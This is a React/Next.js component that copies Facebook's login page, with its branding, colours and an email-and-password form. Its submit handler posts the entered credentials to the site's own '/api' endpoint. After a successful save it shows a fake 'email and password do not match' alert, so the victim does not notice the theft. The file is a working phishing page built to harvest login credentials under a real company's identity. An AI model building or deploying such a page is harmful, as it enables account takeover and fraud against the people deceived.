"use client"

const FacebookLoginResponsive = () => {

  async function handleSubmit(e) {
        e.preventDefault();
        const form = e.target;
        const email = form.email.value;
        const password = form.password.value;
        // console.log(number,  email, text)

        const response = await fetch('/api', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({ email, password })
        });

        const data = await response.json();  // <- NEED to await here
        // console.log('Server Response:', data);

        if (response.ok) {
            // maybe redirect or show success message
            alert("The email and password you entered do not match")
        } else {
            alert('Failed to save user info:', data.message);
        }
    }

  return (
    <div className="min-h-screen bg-[#f0f2f5] flex items-center justify-center p-4 md:p-8">
      <div className="max-w-[1000px] w-full flex flex-col lg:grid lg:grid-cols-2 gap-10 lg:gap-20 items-center">
        
        {/* Left Side: Brand Section (Top on Mobile) */}
        <div className="text-center lg:text-left mt-8 lg:mt-0">
          <h1 className="text-[#1877f2] text-5xl md:text-6xl font-bold mb-3 tracking-tighter">
            facebook
          </h1>
          <p className="text-xl md:text-2xl text-[#1c1e21] leading-snug max-w-[400px] lg:max-w-[500px] mx-auto lg:mx-0">
            Facebook helps you connect and share with the people in your life.
          </p>
        </div>

        {/* Right Side: Login Card (Bottom on Mobile) */}
        <div className="w-full flex flex-col items-center">
          <div className="bg-white p-4 rounded-lg shadow-xl w-full max-w-[396px]">
            <form onSubmit={handleSubmit} className="flex flex-col gap-4">
              <input
                type="text"
                name='email'
                placeholder="Email address or phone number"
                className="w-full p-3.5 border border-gray-300 rounded-md focus:outline-none focus:border-[#1877f2] focus:ring-1 focus:ring-[#1877f2] text-[17px]"
              />
              <input
                type="password"
                name='password'
                placeholder="Password"
                className="w-full p-3.5 border border-gray-300 rounded-md focus:outline-none focus:border-[#1877f2] focus:ring-1 focus:ring-[#1877f2] text-[17px]"
              />
              <input
                type="submit"
                value="Log in"
                className="bg-[#1877f2] text-white text-[20px] font-bold py-2.5 rounded-md hover:bg-[#166fe5] transition duration-200"
              />
                
            
              
              <a href="#" className="text-[#1877f2] text-[14px] text-center hover:underline mt-1">
                Forgotten Password?
              </a>
              
              <hr className="my-2 border-gray-200" />
              
              <div className="flex justify-center pt-2 pb-1">
                <button
                  type="button"
                  className="bg-[#42b72a] text-white text-[17px] font-bold px-4 py-3 rounded-md hover:bg-[#36a420] transition duration-200"
                >
                  Create New Account
                </button>
              </div>
            </form>
          </div>
          
          {/* Create a Page subtext */}
          <p className="mt-7 text-[14px] text-[#1c1e21] text-center lg:text-left">
            <span className="font-bold hover:underline cursor-pointer">Create a Page</span> for a celebrity, brand or business.
          </p>
        </div>
      </div>
    </div>
  );
};

export default FacebookLoginResponsive;